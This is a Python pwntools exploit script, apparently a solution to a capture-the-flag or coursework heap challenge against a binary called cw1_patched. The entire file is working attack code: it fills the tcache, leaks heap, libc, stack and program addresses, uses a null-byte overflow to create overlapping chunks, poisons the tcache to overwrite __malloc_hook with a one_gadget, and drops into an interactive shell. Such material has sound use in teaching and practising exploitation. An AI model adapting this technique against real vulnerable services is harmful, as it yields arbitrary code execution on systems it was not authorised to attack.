#!/bin/python3
from pwn import *
 
# === Context and Binary Setup ===
context.log_level = 'debug'
context.arch = 'amd64'
 
PROCESS_NAME = './cw1_patched'
elf = context.binary = ELF(PROCESS_NAME)
libc = ELF('./libc.so.6')
 
 
# === Connection Handler ===
def connect():
    if args.REMOTE:
        print(f"[*] Connecting to 127.0.0.1 : 1337")
        return remote("127.0.0.1", 1337, ssl=False)
    else:
        print(f'[*] Executing {elf.path}.')
        return process([elf.path])
 
 
# === Menu Actions ===
def add(idx, size):
    p.sendlineafter(b'option: ', b'1')
    p.sendlineafter(b': ', str(idx).encode())
    p.sendlineafter(b': ', str(size).encode())
 
def free(idx):
    p.sendlineafter(b'option: ', b'2')
    p.sendlineafter(b': ', str(idx).encode())
 
def write(idx, data):
    p.sendlineafter(b'option: ', b'3')
    p.sendlineafter(b': ', str(idx).encode())
    p.sendafter(b':', data)
    p.sendafter(b': ', b'n')
 
def view(idx):
    p.sendlineafter(b'option: ', b'4')
    p.sendlineafter(b': ', str(idx).encode())
 
def edit(idx, data):
    p.sendlineafter(b'option: ', b'5')
    p.sendlineafter(b': ', str(idx).encode())
    p.sendafter(b': ', data)
 
 
# === Exploit Steps ===
p = connect()
 
# --- Step 1: Fill Tcache ---
print("[+] Filling Tcache 0x100 ...")
for i in range(11):
    add(i, 0xf8)
for i in range(7):
    free(i)
 
# --- Step 2: Leak Heap Base ---
print("[+] Leaks ...")
add(0, 0xf8)
view(0)
heap_base = u64(p.recv(8)) - 0x7a0
print("[i] Heap Base:", hex(heap_base))
free(0)
 
# --- Step 3: Null Byte Attack ---
print("[+] NULL byte Attack ...")
write(8, b'A' * 0xf8)
edit(8, b'B' * 0xf8 + b'\x00')
edit(8, b'C' * 0xf0 + p64(0x1f0))
write(7, p64(0) + p64(0x1f0) + p64(heap_base + 0x9a0) * 2)
 
# --- Step 4: Leak Libc Base ---
free(9)
view(7)
p.recv(0x10)
libc.address = u64(p.recv(8)) - 0x1ecbe0
print("[i] Libc Base:", hex(libc.address))
 
# --- Step 5: Empty Tcache ---
print("[+] Emptying tcache")
for i in range(7):
    add(i, 0xf8)
add(11, 0x2e8)
free(0)
free(8)
write(11, b'X' * 0xe8 + p64(0x101) + p64(heap_base + 0x10))
add(0, 0xf8)
add(12, 0xf8)
 
# --- Step 6: Leak Stack Address ---
write(12, b'\x07' * 0xf0 + p64(libc.sym.environ))
add(13, 0xf8)
view(12)
p.recv(0xf0)
stack = u64(p.recv(8))
print("[i] Stack:", hex(stack))
 
# --- Step 7: Leak .text Address ---
write(12, b'\x07' * 0xf0 + p64(stack - 0xc8))
add(14, 0xf8)
view(12)
p.recv(0xf0)
elf.address = u64(p.recv(8)) - 0x1320
print("[i] .text:", hex(elf.address))
 
# --- Step 8: Overwrite malloc_hook ---
file_entry = elf.address + 0x5040
write(12, b'\x07' * 0xf0 + p64(file_entry))
add(15, 0xf8)
edit(15, p64(libc.sym.__malloc_hook - 8)[:6])
edit(0, p64(0x101)[:6])
one_gadget = libc.address + 0xe3b01
edit(15, p64(libc.sym.__malloc_hook)[:6])
write(0, p64(one_gadget)[:6])
 
# --- Step 9: Trigger One Gadget ---
add(16, 0xdeadbeef)
 
# --- Step 10: Get Shell ---
p.interactive()
